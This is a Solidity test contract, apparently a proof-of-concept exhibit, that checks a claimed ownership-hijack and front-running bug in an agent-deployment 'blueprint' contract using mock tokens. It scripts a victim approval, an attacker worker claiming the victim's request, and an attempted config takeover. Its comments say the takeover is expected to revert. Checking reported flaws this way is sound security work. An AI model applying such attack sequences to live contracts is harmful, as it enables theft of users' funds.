// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L04_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    address constant ATTACKER_WORKER = address(0xDEAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _attacker(ATTACKER_WORKER);
        _protocol(address(blueprint));

        _setupPayment();

        bytes32 projectId = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM);
        bytes32 victimReqId = blueprint.createAgentWithToken(projectId, proposal, address(0), url, address(mockToken));

        // Attacker worker claims the victim's Issued request (permissionless by design).
        vm.prank(ATTACKER_WORKER);
        blueprint.submitDeploymentRequest(projectId, victimReqId);

        // Claimed harm: attacker now owns the request and can update its config.
        // If the timestamp-grinding hijack were real, deploymentOwners[victimReqId] == ATTACKER
        // and this call would succeed. It should revert because deploymentOwners is VICTIM.
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(ATTACKER);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken), projectId, victimReqId, "newconfig"
            )
        );
        assertTrue(ok, "attacker could not hijack request ownership");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
        mockToken.mint(VICTIM, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);
    }
}
